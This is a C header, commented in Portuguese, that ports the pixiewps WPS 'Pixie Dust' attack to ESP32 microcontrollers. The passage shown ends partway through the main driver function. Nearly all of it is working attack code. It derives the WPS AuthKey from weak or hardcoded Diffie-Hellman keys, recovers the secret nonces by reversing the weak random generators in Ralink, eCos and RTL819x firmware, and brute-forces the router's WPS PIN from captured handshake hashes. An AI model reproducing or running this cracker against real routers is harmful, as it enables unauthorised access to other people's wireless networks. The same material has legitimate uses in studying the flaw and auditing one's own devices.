/*
 * pixiewps_esp.h - Port do algoritmo do pixiewps (wiire) para ESP32.
 *
 * Modos: RT/MT (LFSR ralink), eCos simple, eCos simplest, RTL819x (glibc yura).
 * Deriva AuthKey (DH pequeno / RTL -> SHA256 -> KDF) e faz crack do PIN em
 * dois halves com HMAC-SHA256 pre-computado.
 *
 * Baseado em pixiewps (GPL-3.0+).
 */

#ifndef PIXIEWPS_ESP_H
#define PIXIEWPS_ESP_H

#include <stdint.h>
#include <stdbool.h>
#include <string.h>
#include <stdlib.h>
#include <time.h>

#include <mbedtls/sha256.h>
#include <mbedtls/bignum.h>

#define PWP_PIN_LEN           8
#define PWP_PKEY_LEN          192
#define PWP_HASH_LEN          32
#define PWP_AUTHKEY_LEN       32
#define PWP_KEYWRAPKEY_LEN    16
#define PWP_EMSK_LEN          32
#define PWP_NONCE_LEN         16
#define PWP_SECRET_NONCE_LEN  16
#define PWP_PSK_LEN           16
#define PWP_BSSID_LEN         6

#define PWP_NONE              0
#define PWP_RT                1
#define PWP_ECOS_SIMPLE       2
#define PWP_RTL819x           3
#define PWP_ECOS_SIMPLEST     4

/* Distancia (em segundos/seed) que o pixiewps varre para achar o seed do
 * glibc a partir do E-Nonce (MODE3_TRIES). */
#define PWP_RTL_SEARCH_RANGE  60000

#define PWP_SET_RTL_PRIV_KEY(x) memset((x), 0x55, PWP_PKEY_LEN)

static const uint8_t PWP_WPS_RTL_PKE[PWP_PKEY_LEN] = {
    0xD0,0x14,0x1B,0x15, 0x65,0x6E,0x96,0xB8, 0x5F,0xCE,0xAD,0x2E, 0x8E,0x76,0x33,0x0D,
    0x2B,0x1A,0xC1,0x57, 0x6B,0xB0,0x26,0xE7, 0xA3,0x28,0xC0,0xE1, 0xBA,0xF8,0xCF,0x91,
    0x66,0x43,0x71,0x17, 0x4C,0x08,0xEE,0x12, 0xEC,0x92,0xB0,0x51, 0x9C,0x54,0x87,0x9F,
    0x21,0x25,0x5B,0xE5, 0xA8,0x77,0x0E,0x1F, 0xA1,0x88,0x04,0x70, 0xEF,0x42,0x3C,0x90,
    0xE3,0x4D,0x78,0x47, 0xA6,0xFC,0xB4,0x92, 0x45,0x63,0xD1,0xAF, 0x1D,0xB0,0xC4,0x81,
    0xEA,0xD9,0x85,0x2C, 0x51,0x9B,0xF1,0xDD, 0x42,0x9C,0x16,0x39, 0x51,0xCF,0x69,0x18,
    0x1B,0x13,0x2A,0xEA, 0x2A,0x36,0x84,0xCA, 0xF3,0x5B,0xC5,0x4A, 0xCA,0x1B,0x20,0xC8,
    0x8B,0xB3,0xB7,0x33, 0x9F,0xF7,0xD5,0x6E, 0x09,0x13,0x9D,0x77, 0xF0,0xAC,0x58,0x07,
    0x90,0x97,0x93,0x82, 0x51,0xDB,0xBE,0x75, 0xE8,0x67,0x15,0xCC, 0x6B,0x7C,0x0C,0xA9,
    0x45,0xFA,0x8D,0xD8, 0xD6,0x61,0xBE,0xB7, 0x3B,0x41,0x40,0x32, 0x79,0x8D,0xAD,0xEE,
    0x32,0xB5,0xDD,0x61, 0xBF,0x10,0x5F,0x18, 0xD8,0x92,0x17,0x76, 0x0B,0x75,0xC5,0xD9,
    0x66,0xA5,0xA4,0x90, 0x47,0x2C,0xEB,0xA9, 0xE3,0xB4,0x22,0x4F, 0x3D,0x89,0xFB,0x2B
};

static const uint8_t PWP_DH_GROUP5_PRIME[PWP_PKEY_LEN] = {
    0xFF,0xFF,0xFF,0xFF, 0xFF,0xFF,0xFF,0xFF, 0xC9,0x0F,0xDA,0xA2, 0x21,0x68,0xC2,0x34,
    0xC4,0xC6,0x62,0x8B, 0x80,0xDC,0x1C,0xD1, 0x29,0x02,0x4E,0x08, 0x8A,0x67,0xCC,0x74,
    0x02,0x0B,0xBE,0xA6, 0x3B,0x13,0x9B,0x22, 0x51,0x4A,0x08,0x79, 0x8E,0x34,0x04,0xDD,
    0xEF,0x95,0x19,0xB3, 0xCD,0x3A,0x43,0x1B, 0x30,0x2B,0x0A,0x6D, 0xF2,0x5F,0x14,0x37,
    0x4F,0xE1,0x35,0x6D, 0x6D,0x51,0xC2,0x45, 0xE4,0x85,0xB5,0x76, 0x62,0x5E,0x7E,0xC6,
    0xF4,0x4C,0x42,0xE9, 0xA6,0x37,0xED,0x6B, 0x0B,0xFF,0x5C,0xB6, 0xF4,0x06,0xB7,0xED,
    0xEE,0x38,0x6B,0xFB, 0x5A,0x89,0x9F,0xA5, 0xAE,0x9F,0x24,0x11, 0x7C,0x4B,0x1F,0xE6,
    0x49,0x28,0x66,0x51, 0xEC,0xE4,0x5B,0x3D, 0xC2,0x00,0x7C,0xB8, 0xA1,0x63,0xBF,0x05,
    0x98,0xDA,0x48,0x36, 0x1C,0x55,0xD3,0x9A, 0x69,0x16,0x3F,0xA8, 0xFD,0x24,0xCF,0x5F,
    0x83,0x65,0x5D,0x23, 0xDC,0xA3,0xAD,0x96, 0x1C,0x62,0xF3,0x56, 0x20,0x85,0x52,0xBB,
    0x9E,0xD5,0x29,0x07, 0x70,0x96,0x96,0x6D, 0x67,0x0C,0x35,0x4E, 0x4A,0xBC,0x98,0x04,
    0xF1,0x74,0x6C,0x08, 0xCA,0x23,0x73,0x27, 0xFF,0xFF,0xFF,0xFF, 0xFF,0xFF,0xFF,0xFF
};

static const uint32_t PWP_GLIBC_SEED_TBL[31 + 3] = {
    0x0128e83b, 0x00dafa31, 0x009f4828, 0x00f66443, 0x00bee24d, 0x00817005, 0x00cb918f,
    0x00a64845, 0x0069c3cf, 0x00a76dbd, 0x0090a848, 0x0057025f, 0x0089126c, 0x007d9a8f,
    0x0048252a, 0x006fb2d4, 0x006ccc15, 0x003c5744, 0x005a998f, 0x005df917, 0x0032ed77,
    0x00492688, 0x0050e901, 0x002b5f57, 0x003acd0b, 0x00456b7a, 0x0025413d, 0x002f11f4,
    0x003b564d, 0x00203f14, 0x002589fc, 0x003283f8, 0x001c17e4, 0x001dd823
};

static const uint8_t PWP_KDF_SALT[] = {
    0x57,0x69,0x2D,0x46, 0x69,0x20,0x45,0x61, 0x73,0x79,0x20,0x61, 0x6E,0x64,0x20,0x53,
    0x65,0x63,0x75,0x72, 0x65,0x20,0x4B,0x65, 0x79,0x20,0x44,0x65, 0x72,0x69,0x76,0x61,
    0x74,0x69,0x6F,0x6E
};

struct PwpInput {
    const uint8_t *pke;
    const uint8_t *pkr;
    const uint8_t *e_hash1;
    const uint8_t *e_hash2;
    const uint8_t *authkey;
    const uint8_t *e_nonce;
    const uint8_t *r_nonce;
    const uint8_t *e_bssid;
    bool small_dh_keys;
    /* Janela de tempo (epoch, segundos) da captura, para o modo RTL819x.
     * Se 0, usa time(NULL) +/- 1 dia como o pixiewps faz por padrao. */
    uint32_t start;
    uint32_t end;
};

struct PwpResult {
    bool     found;
    int      mode;
    char     pin[PWP_PIN_LEN + 1];
    uint8_t  e_s1[PWP_SECRET_NONCE_LEN];
    uint8_t  e_s2[PWP_SECRET_NONCE_LEN];
};

struct PwpHmacCtx {
    mbedtls_sha256_context ictx;
    mbedtls_sha256_context octx;
};

static void pwp_hmac_init(PwpHmacCtx *h, const uint8_t *key, size_t keylen) {
    uint8_t ipad[64], opad[64];
    uint8_t khash[PWP_HASH_LEN];
    memset(ipad, 0x36, 64);
    memset(opad, 0x5C, 64);

    if (keylen > 64) {
        mbedtls_sha256_context c;
        mbedtls_sha256_init(&c);
        mbedtls_sha256_starts_ret(&c, 0);
        mbedtls_sha256_update_ret(&c, key, keylen);
        mbedtls_sha256_finish_ret(&c, khash);
        mbedtls_sha256_free(&c);
        for (int i = 0; i < PWP_HASH_LEN; i++) {
            ipad[i] ^= khash[i];
            opad[i] ^= khash[i];
        }
    } else {
        for (size_t i = 0; i < keylen; i++) {
            ipad[i] ^= key[i];
            opad[i] ^= key[i];
        }
    }

    mbedtls_sha256_init(&h->ictx);
    mbedtls_sha256_starts_ret(&h->ictx, 0);
    mbedtls_sha256_update_ret(&h->ictx, ipad, 64);

    mbedtls_sha256_init(&h->octx);
    mbedtls_sha256_starts_ret(&h->octx, 0);
    mbedtls_sha256_update_ret(&h->octx, opad, 64);
}

static void pwp_hmac_yield(const PwpHmacCtx *h, const uint8_t *input,
                           size_t ilen, uint8_t *output) {
    mbedtls_sha256_context ctx;
    uint8_t hash[PWP_HASH_LEN];

    mbedtls_sha256_clone(&ctx, &h->ictx);
    mbedtls_sha256_update_ret(&ctx, input, ilen);
    mbedtls_sha256_finish_ret(&ctx, hash);
    mbedtls_sha256_free(&ctx);

    mbedtls_sha256_clone(&ctx, &h->octx);
    mbedtls_sha256_update_ret(&ctx, hash, sizeof hash);
    mbedtls_sha256_finish_ret(&ctx, output);
    mbedtls_sha256_free(&ctx);
}

static void pwp_hmac_full(const uint8_t *key, size_t keylen,
                          const uint8_t *input, size_t ilen, uint8_t *output) {
    PwpHmacCtx h;
    pwp_hmac_init(&h, key, keylen);
    pwp_hmac_yield(&h, input, ilen, output);
    mbedtls_sha256_free(&h.ictx);
    mbedtls_sha256_free(&h.octx);
}

static void pwp_sha256(const uint8_t *in, size_t ilen, uint8_t *out) {
    mbedtls_sha256_context c;
    mbedtls_sha256_init(&c);
    mbedtls_sha256_starts_ret(&c, 0);
    mbedtls_sha256_update_ret(&c, in, ilen);
    mbedtls_sha256_finish_ret(&c, out);
    mbedtls_sha256_free(&c);
}

static inline uint8_t pwp_pin_checksum(uint32_t pin) {
    unsigned acc = 0;
    while (pin) {
        acc += 3 * (pin % 10);
        pin /= 10;
        acc += pin % 10;
        pin /= 10;
    }
    return (10 - acc % 10) % 10;
}

static inline bool pwp_pin_valid(uint32_t pin) {
    return pwp_pin_checksum(pin / 10) == (pin % 10);
}

static void pwp_uint_to_char_array(unsigned v, int width, char *out) {
    for (int i = width - 1; i >= 0; i--) {
        out[i] = '0' + (v % 10);
        v /= 10;
    }
}

static bool pwp_check_small_dh_keys(const uint8_t *data) {
    int i = PWP_PKEY_LEN - 2;
    while (--i) {
        if (data[i] != 0) break;
    }
    return (i == 0 && data[PWP_PKEY_LEN - 1] == 0x02);
}

static void pwp_kdf(const uint8_t *key, uint8_t *authkey) {
    const uint32_t kdk_len = (PWP_AUTHKEY_LEN + PWP_KEYWRAPKEY_LEN + PWP_EMSK_LEN) * 8;
    uint8_t buffer[4 + sizeof(PWP_KDF_SALT) + 4];
    uint8_t res[3 * PWP_HASH_LEN];

    for (uint32_t i = 1; i < 4; i++) {
        uint32_t be = ((i & 0xFF) << 24) | (((i >> 8) & 0xFF) << 16) |
                      (((i >> 16) & 0xFF) << 8) | ((i >> 24) & 0xFF);
        memcpy(buffer, &be, 4);
        memcpy(buffer + 4, PWP_KDF_SALT, sizeof(PWP_KDF_SALT));
        be = ((kdk_len & 0xFF) << 24) | (((kdk_len >> 8) & 0xFF) << 16) |
             (((kdk_len >> 16) & 0xFF) << 8) | ((kdk_len >> 24) & 0xFF);
        memcpy(buffer + 4 + sizeof(PWP_KDF_SALT), &be, 4);
        pwp_hmac_full(key, PWP_HASH_LEN, buffer, sizeof buffer,
                      res + (i - 1) * PWP_HASH_LEN);
    }
    memcpy(authkey, res, PWP_AUTHKEY_LEN);
}

/* ------------------------------------------------------------------------- */
/* PRNG ralink (RT/MT) - LFSR, igual ao pixiewps                            */
/* ------------------------------------------------------------------------- */
struct PwpRalinkState { uint32_t sreg; };

static uint8_t pwp_rt_randbyte(struct PwpRalinkState *s) {
    uint8_t r = 0;
    for (int i = 0; i < 8; i++) {
        uint8_t result;
        if (s->sreg & 0x00000001) {
            s->sreg = ((s->sreg ^ 0x80000057) >> 1) | 0x80000000;
            result = 1;
        } else {
            s->sreg = s->sreg >> 1;
            result = 0;
        }
        r = (uint8_t)((r << 1) | result);
    }
    return r;
}

static void pwp_rt_randstate_restore(struct PwpRalinkState *s, uint8_t r) {
    for (int i = 0; i < 8; i++) {
        const uint8_t result = r & 1;
        r = (uint8_t)(r >> 1);
        if (result) {
            s->sreg = ((s->sreg << 1) ^ 0x80000057) | 0x00000001;
        } else {
            s->sreg = s->sreg << 1;
        }
    }
}

static uint8_t pwp_rt_randbyte_backwards(struct PwpRalinkState *s) {
    uint8_t r = 0;
    for (int i = 0; i < 8; i++) {
        uint8_t result;
        if (s->sreg & 0x80000000) {
            s->sreg = ((s->sreg << 1) ^ 0x80000057) | 0x00000001;
            result = 1;
        } else {
            s->sreg = s->sreg << 1;
            result = 0;
        }
        r |= (uint8_t)(result << i);
    }
    return r;
}

/* ------------------------------------------------------------------------- */
/* PRNG eCos                                                                 */
/* ------------------------------------------------------------------------- */
static uint32_t pwp_ecos_rand_simple(uint32_t *seed) {
    uint32_t s = *seed;
    uint32_t uret;
    s = (s * 1103515245) + 12345;
    uret = s & 0xffe00000;
    s = (s * 1103515245) + 12345;
    uret += (s & 0xfffc0000) >> 11;
    s = (s * 1103515245) + 12345;
    uret += (s & 0xfe000000) >> (11 + 14);
    *seed = s;
    return uret;
}

static uint32_t pwp_ecos_rand_simplest(uint32_t *seed) {
    *seed = (*seed * 1103515245) + 12345;
    return *seed;
}

/* ------------------------------------------------------------------------- */
/* PRNG glibc "yura" (RTL819x)                                               */
/* ------------------------------------------------------------------------- */
static void pwp_rtl_nonce_fill(uint8_t *nonce, uint32_t seed) {
    uint32_t word0 = 0, word1 = 0, word2 = 0, word3 = 0;

    for (int j = 0; j < 31; j++) {
        word0 += seed * PWP_GLIBC_SEED_TBL[j + 3];
        word1 += seed * PWP_GLIBC_SEED_TBL[j + 2];
        word2 += seed * PWP_GLIBC_SEED_TBL[j + 1];
        word3 += seed * PWP_GLIBC_SEED_TBL[j + 0];

        uint64_t p = 16807ULL * seed;
        p = (p >> 31) + (p & 0x7fffffff);
        seed = (uint32_t)((p >> 31) + (p & 0x7fffffff));
    }

    uint32_t w[4] = {word0 >> 1, word1 >> 1, word2 >> 1, word3 >> 1};
    for (int i = 0; i < 4; i++) {
        nonce[i * 4 + 0] = (uint8_t)(w[i] >> 24);
        nonce[i * 4 + 1] = (uint8_t)(w[i] >> 16);
        nonce[i * 4 + 2] = (uint8_t)(w[i] >> 8);
        nonce[i * 4 + 3] = (uint8_t)(w[i]);
    }
}

/* Igual ao glibc_fast_seed do pixiewps: usado para pre-filtrar o seed. */
static uint32_t pwp_glibc_fast_seed(uint32_t seed) {
    uint32_t word0 = 0;
    for (int j = 3; j < 31 + 3 - 1; j++) {
        word0 += seed * PWP_GLIBC_SEED_TBL[j];
        uint64_t p = 16807ULL * seed;
        p = (p >> 31) + (p & 0x7fffffff);
        seed = (uint32_t)((p >> 31) + (p & 0x7fffffff));
    }
    return (word0 + seed * PWP_GLIBC_SEED_TBL[33]) >> 1;
}

/* O pixiewps compara o nonce gerado, em big-endian, com e_nonce.
 * glibc_fast_nonce == rtl_nonce_fill (mesma tabela/loop). */
static bool pwp_rtl_nonce_eq(uint32_t seed, const uint8_t *enonce) {
    uint8_t buf[PWP_NONCE_LEN];
    pwp_rtl_nonce_fill(buf, seed);
    return memcmp(buf, enonce, PWP_NONCE_LEN) == 0;
}

struct PwpWork {
    const PwpInput *in;
    uint8_t  pke[PWP_PKEY_LEN];
    uint8_t  pkr[PWP_PKEY_LEN];
    uint8_t  e_hash1[PWP_HASH_LEN];
    uint8_t  e_hash2[PWP_HASH_LEN];
    uint8_t  authkey[PWP_AUTHKEY_LEN];
    uint8_t  e_nonce[PWP_NONCE_LEN];
    uint8_t  r_nonce[PWP_NONCE_LEN];
    uint8_t  e_bssid[PWP_BSSID_LEN];
    uint8_t  dhkey[PWP_HASH_LEN];
    uint8_t  kdk[PWP_HASH_LEN];
    uint8_t  kdk_buf[PWP_NONCE_LEN * 2 + PWP_BSSID_LEN];
    uint8_t  e_s1[PWP_SECRET_NONCE_LEN];
    uint8_t  e_s2[PWP_SECRET_NONCE_LEN];
    uint8_t  psk1[PWP_HASH_LEN];
    uint8_t  psk2[PWP_HASH_LEN];
    uint8_t  empty_psk[PWP_HASH_LEN];
    bool     small_dh_keys;
    uint32_t start;
    uint32_t end;
};

static void pwp_rd(const uint8_t *src, uint8_t *dst, size_t n) {
    if (src) memcpy(dst, src, n); else memset(dst, 0, n);
}

/* Verifica um half do PIN contra o E-Hash com HMAC pre-computado. */
static bool pwp_check_pin_half(const PwpHmacCtx *hctx, const char pinhalf[4],
                               uint8_t *psk, const uint8_t *es,
                               PwpWork *w, const uint8_t *ehash) {
    uint8_t buffer[PWP_SECRET_NONCE_LEN + PWP_PSK_LEN + PWP_PKEY_LEN * 2];
    uint8_t result[PWP_HASH_LEN];

    pwp_hmac_yield(hctx, (const uint8_t *)pinhalf, 4, psk);
    memcpy(buffer, es, PWP_SECRET_NONCE_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN, psk, PWP_PSK_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN + PWP_PSK_LEN, w->pke, PWP_PKEY_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN + PWP_PSK_LEN + PWP_PKEY_LEN,
           w->pkr, PWP_PKEY_LEN);
    pwp_hmac_yield(hctx, buffer, sizeof buffer, result);

    return memcmp(result, ehash, PWP_HASH_LEN) == 0;
}

static bool pwp_check_empty_pin_half(const uint8_t *es, PwpWork *w,
                                     const uint8_t *ehash) {
    uint8_t buffer[PWP_SECRET_NONCE_LEN + PWP_PSK_LEN + PWP_PKEY_LEN * 2];
    uint8_t result[PWP_HASH_LEN];

    memcpy(buffer, es, PWP_SECRET_NONCE_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN, w->empty_psk, PWP_PSK_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN + PWP_PSK_LEN, w->pke, PWP_PKEY_LEN);
    memcpy(buffer + PWP_SECRET_NONCE_LEN + PWP_PSK_LEN + PWP_PKEY_LEN,
           w->pkr, PWP_PKEY_LEN);
    pwp_hmac_full(w->authkey, PWP_AUTHKEY_LEN, buffer, sizeof buffer, result);

    return memcmp(result, ehash, PWP_HASH_LEN) == 0;
}

static void pwp_hmac_free(PwpHmacCtx *hc) {
    mbedtls_sha256_free(&hc->ictx);
    mbedtls_sha256_free(&hc->octx);
}

/* Retorna 1 se achou half numerico, -1 se PIN vazio, 0 se nao achou. */
static int pwp_crack_first_half(PwpWork *w, char *pin, const uint8_t *es1) {
    pin[0] = 0;

    if (pwp_check_empty_pin_half(es1, w, w->e_hash1)) {
        memcpy(w->psk1, w->empty_psk, PWP_HASH_LEN);
        return -1;
    }

    uint8_t psk[PWP_HASH_LEN];
    PwpHmacCtx hc;
    pwp_hmac_init(&hc, w->authkey, PWP_AUTHKEY_LEN);

    for (unsigned fh = 0; fh < 10000; fh++) {
        pwp_uint_to_char_array(fh, 4, pin);
        if (pwp_check_pin_half(&hc, pin, psk, es1, w, w->e_hash1)) {
            pin[4] = 0;
            memcpy(w->psk1, psk, sizeof psk);
            pwp_hmac_free(&hc);
            return 1;
        }
    }
    pwp_hmac_free(&hc);
    return 0;
}

static int pwp_crack_second_half(PwpWork *w, char *pin) {
    if (!pin[0] && pwp_check_empty_pin_half(w->e_s2, w, w->e_hash2)) {
        memcpy(w->psk2, w->empty_psk, PWP_HASH_LEN);
        return 1;
    }

    unsigned fh = (unsigned)atoi(pin);
    char *s = pin + strlen(pin);
    uint8_t psk[PWP_HASH_LEN];
    PwpHmacCtx hc;
    pwp_hmac_init(&hc, w->authkey, PWP_AUTHKEY_LEN);

    for (unsigned sh = 0; sh < 1000; sh++) {
        unsigned cd = pwp_pin_checksum(fh * 1000 + sh);
        unsigned csh = sh * 10 + cd;
        pwp_uint_to_char_array(csh, 4, s);
        if (pwp_check_pin_half(&hc, s, psk, w->e_s2, w, w->e_hash2)) {
            memcpy(w->psk2, psk, sizeof psk);
            pin[8] = 0;
            pwp_hmac_free(&hc);
            return 1;
        }
    }
    for (unsigned sh = 0; sh < 10000; sh++) {
        if (pwp_pin_valid(fh * 10000 + sh)) continue;
        pwp_uint_to_char_array(sh, 4, s);
        if (pwp_check_pin_half(&hc, s, psk, w->e_s2, w, w->e_hash2)) {
            memcpy(w->psk2, psk, sizeof psk);
            pin[8] = 0;
            pwp_hmac_free(&hc);
            return 1;
        }
    }
    pwp_hmac_free(&hc);
    return 0;
}

/* crack completo (first + second half). Retorna true se PIN achado. */
static bool pwp_crack(PwpWork *w, char *pin) {
    int r = pwp_crack_first_half(w, pin, w->e_s1);
    if (r == 0) return false;
    return pwp_crack_second_half(w, pin) != 0;
}

/* ------------------------------------------------------------------------- */
/* Modo RTL819x                                                              */
/* ------------------------------------------------------------------------- */
/* Acha o seed do E-Nonce (M1) varrendo a janela [start,end] de epoch e
 * filtrando por glibc_fast_seed. Retorna true e *seed se achar. */
static bool pwp_rtl_find_seed(PwpWork *w, uint32_t *seed_out) {
    uint32_t start = w->start;
    uint32_t end = w->end;
    if (start == 0 && end == 0) {
        /* Default do pixiewps: varre de "agora" para tras ~1 dia */
        time_t now = time(NULL);
        start = (uint32_t)now;
        end = (uint32_t)(now > 86400 ? now - 86400 : 0);
    }
    if (start < end) { uint32_t t = start; start = end; end = t; }

    uint32_t enonce0 = ((uint32_t)w->e_nonce[0] << 24) |
                       ((uint32_t)w->e_nonce[1] << 16) |
                       ((uint32_t)w->e_nonce[2] << 8) |
                       ((uint32_t)w->e_nonce[3]);

    for (uint32_t seed = start; seed > end; seed--) {
        if (pwp_glibc_fast_seed(seed) == enonce0) {
            if (pwp_rtl_nonce_eq(seed, w->e_nonce)) {
                *seed_out = seed;
                return true;
            }
        }
        if (seed == 0) break;
    }
    return false;
}

/* Busca o E-S1 do RTL819x: testa seeds proximos (+- range) e verificacao da
 * primeira metade do PIN contra E-Hash1 com E-S1 = rtl_nonce_fill(seed). */
static bool pwp_rtl_find_es1(PwpWork *w, uint32_t base_seed,
                             uint32_t *found_seed, char *pin_out) {
    char pin[PWP_PIN_LEN + 1];
    uint8_t nonce[PWP_SECRET_NONCE_LEN];

    for (int dist = 0; dist < PWP_RTL_SEARCH_RANGE; dist++) {
        uint32_t seeds[2];
        seeds[0] = (uint32_t)(base_seed + dist);
        seeds[1] = (uint32_t)(base_seed - dist);
        int n = (dist == 0) ? 1 : 2;
        for (int k = 0; k < n; k++) {
            uint32_t sd = seeds[k];
            pwp_rtl_nonce_fill(nonce, sd);
            if (pwp_crack_first_half(w, pin, nonce) != 0) {
                *found_seed = sd;
                strncpy(pin_out, pin, PWP_PIN_LEN);
                pin_out[PWP_PIN_LEN] = 0;
                return true;
            }
        }
    }
    return false;
}

/* Com o seed do E-S1 achado, tenta E-S2 = rtl_nonce_fill(seed + j), j=0..9 */
static bool pwp_rtl_find_es2(PwpWork *w, uint32_t s1_seed, char *pin) {
    char pin_copy[PWP_PIN_LEN + 1];
    strncpy(pin_copy, pin, PWP_PIN_LEN);
    pin_copy[PWP_PIN_LEN] = 0;

    for (int j = 0; j < 10; j++) {
        strncpy(pin, pin_copy, PWP_PIN_LEN);
        pin[PWP_PIN_LEN] = 0;
        pwp_rtl_nonce_fill(w->e_s2, s1_seed + j);
        if (pwp_crack_second_half(w, pin)) return true;
    }
    return false;
}

static int pwp_run_rtl819x(PwpWork *w, char *pin) {
    uint32_t seed = 0;
    if (!pwp_rtl_find_seed(w, &seed)) return PWP_NONE;

    uint32_t s1_seed = 0;
    if (!pwp_rtl_find_es1(w, seed, &s1_seed, pin)) return PWP_NONE;

    pwp_rtl_nonce_fill(w->e_s1, s1_seed);
    if (!pwp_rtl_find_es2(w, s1_seed, pin)) return PWP_NONE;
    return PWP_RTL819x;
}

/* ------------------------------------------------------------------------- */
/* AuthKey                                                                   */
/* ------------------------------------------------------------------------- */
static bool pwp_derive_authkey(PwpWork *w) {
    uint8_t buffer[PWP_PKEY_LEN];

    if (w->small_dh_keys) {
        /* DH pequeno: DHKey = SHA256(PKe) */
        pwp_sha256(w->pke, PWP_PKEY_LEN, w->dhkey);
    } else if (memcmp(w->pke, PWP_WPS_RTL_PKE, PWP_PKEY_LEN) == 0) {
        /* RTL819x: PKr ^ 0x55 (priv key fixa) mod group5 prime */
        uint8_t e_key[PWP_PKEY_LEN];
        PWP_SET_RTL_PRIV_KEY(e_key);

        mbedtls_mpi base, exp, mod, res;
        mbedtls_mpi_init(&base); mbedtls_mpi_init(&exp);
        mbedtls_mpi_init(&mod);  mbedtls_mpi_init(&res);

        int rc = 0;
        rc |= mbedtls_mpi_read_binary(&base, w->pkr, PWP_PKEY_LEN);
        rc |= mbedtls_mpi_read_binary(&exp, e_key, PWP_PKEY_LEN);
        rc |= mbedtls_mpi_read_binary(&mod, PWP_DH_GROUP5_PRIME, PWP_PKEY_LEN);
        if (rc == 0) rc = mbedtls_mpi_exp_mod(&res, &base, &exp, &mod, NULL);
        if (rc == 0) mbedtls_mpi_write_binary(&res, buffer, PWP_PKEY_LEN);

        mbedtls_mpi_free(&base); mbedtls_mpi_free(&exp);
        mbedtls_mpi_free(&mod);  mbedtls_mpi_free(&res);
        if (rc != 0) return false;

        pwp_sha256(buffer, PWP_PKEY_LEN, w->dhkey);
    } else {
        return false;
    }

    memcpy(w->kdk_buf, w->e_nonce, PWP_NONCE_LEN);
    memcpy(w->kdk_buf + PWP_NONCE_LEN, w->r_nonce, PWP_NONCE_LEN);
    memcpy(w->kdk_buf + PWP_NONCE_LEN + PWP_NONCE_LEN, w->e_bssid, PWP_BSSID_LEN);
    pwp_hmac_full(w->dhkey, PWP_HASH_LEN, w->kdk_buf,
                  PWP_NONCE_LEN * 2 + PWP_BSSID_LEN, w->kdk);
    pwp_kdf(w->kdk, w->authkey);
    return true;
}

/* ------------------------------------------------------------------------- */
/* Driver principal                                                          */
/* ------------------------------------------------------------------------- */
static bool pixiewps_crack(const PwpInput *in, PwpResult *out) {
    memset(out, 0, sizeof(*out));
    out->mode = PWP_NONE;

    if (!in->pke || !in->pkr || !in->e_hash1 || !in->e_hash2 || !in->e_nonce)
        return false;

    PwpWork *w = (PwpWork *)calloc(1, sizeof(PwpWork));
    if (!w) return false;
    w->in = in;

    w->small_dh_keys = in->small_dh_keys || pwp_check_small_dh_keys(in->pkr);
    pwp_rd(in->pke, w->pke, PWP_PKEY_LEN);
    pwp_rd(in->pkr, w->pkr, PWP_PKEY_LEN);
    pwp_rd(in->e_hash1, w->e_hash1, PWP_HASH_LEN);
    pwp_rd(in->e_hash2, w->e_hash2, PWP_HASH_LEN);
    pwp_rd(in->e_nonce, w->e_nonce, PWP_NONCE_LEN);
    pwp_rd(in->r_nonce, w->r_nonce, PWP_NONCE_LEN);
    pwp_rd(in->e_bssid, w->e_bssid, PWP_BSSID_LEN);
    w->start = in->start;
    w->end = in->end;

    bool have_authkey = false;
    if (in->authkey) {
        memcpy(w->authkey, in->authkey, PWP_AUTHKEY_LEN);
        have_authkey = true;
    } else {
        have_authkey = pwp_derive_authkey(w);
    }

    char pin[PWP_PIN_LEN + 1];
    memset(pin, 0, sizeof pin);
    int mode = PWP_NONE;

    if (have_authkey) {
        /* HMAC do PIN vazio (usado nos casos de empty pin) */
        pwp_hmac_full(w->authkey, PWP_AUTHKEY_LEN, NULL, 0, w->empty_psk);

        /* 1) RT: E-S1 = E-S2 = 0 */
        memset(w->e_s1, 0, PWP_SECRET_NONCE_LEN);
        memset(w->e_s2, 0, PWP_SECRET_NONCE_LEN);
        if (pwp_crack(w, pin)) mode = PWP_RT;

        /* 2) RT: E-S1 = E-S2 = E-Nonce */
        if (mode == PWP_NONE && memcmp(w->pke, PWP_WPS_RTL_PKE, PWP_PKEY_LEN)) {
            memcpy(w->e_s1, w->e_nonce, PWP_SECRET_NONCE_LEN);
            memcpy(w->e_s2, w->e_nonce, PWP_SECRET_NONCE_LEN);
            if (pwp_crack(w, pin)) mode = PWP_RT;
        }

        /* 3) RT LFSR a partir do E-Nonce */
        if (mode == PWP_NONE) {
            PwpRalinkState prng = {0};
            for (int i = PWP_NONCE_LEN; i--; )
                pwp_rt_randstate_restore(&prng, w->e_nonce[i]);
            uint32_t saved = prng.sreg;
            int j;
            for (j = 0; j < PWP_NONCE_LEN; j++) {
                if (pwp_rt_randbyte(&prng) != w->e_nonce[j]) break;
            }
            if (j == PWP_NONCE_LEN) {
                prng.sreg = saved;
                for (int i = PWP_SECRET_NONCE_LEN; i--; )
                    w->e_s2[i] = pwp_rt_randbyte_backwards(&prng);
                for (int i = PWP_SECRET_NONCE_LEN; i--; )
                    w->e_s1[i] = pwp_rt_randbyte_backwards(&prng);
                if (pwp_crack(w, pin)) mode = PWP_RT;
            }
        }

        /* 4) eCos simple */
        if (mode == PWP_NONE) {
            uint32_t known = ((uint32_t)w->e_nonce[0]) << 25;
            for (uint32_t counter = 0; counter < 0x02000000; counter++) {
                uint32_t seed = known | counter;
                int i;
                for (i = 1; i < PWP_NONCE_LEN; i++) {
                    if (w->e_nonce[i] != (uint8_t)(pwp_ecos_rand_simple(&seed) & 0xff))
                        break;
                }
                if (i == PWP_NONCE_LEN) {
                    uint32_t s = seed;
                    for (int j = 0; j < PWP_SECRET_NONCE_LEN; j++)
                        w->e_s1[j] = (uint8_t)(pwp_ecos_rand_simple(&s) & 0xff);
                    for (int j = 0; j < PWP_SECRET_NONCE_LEN; j++)
                        w->e_s2[j] = (uint8_t)(pwp_ecos_rand_simple(&s) & 0xff);
                    if (pwp_crack(w, pin)) mode = PWP_ECOS_SIMPLE;
                    break;
                }
            }
        }

        /* 5) RTL819x */
        if (mode == PWP_NONE && !w->small_dh_keys &&
            memcmp(w->pke, PWP_WPS_RTL_PKE, PWP_PKEY_LEN) == 0) {
            mode = pwp_run_rtl819x(w, pin);
        }
    }

    if (mode != PWP_NONE) {
        out->found = true;
        out->mode = mode;
        strncpy(out->pin, pin, PWP_PIN_LEN);
        out->pin[PWP_PIN_LEN] = 0;
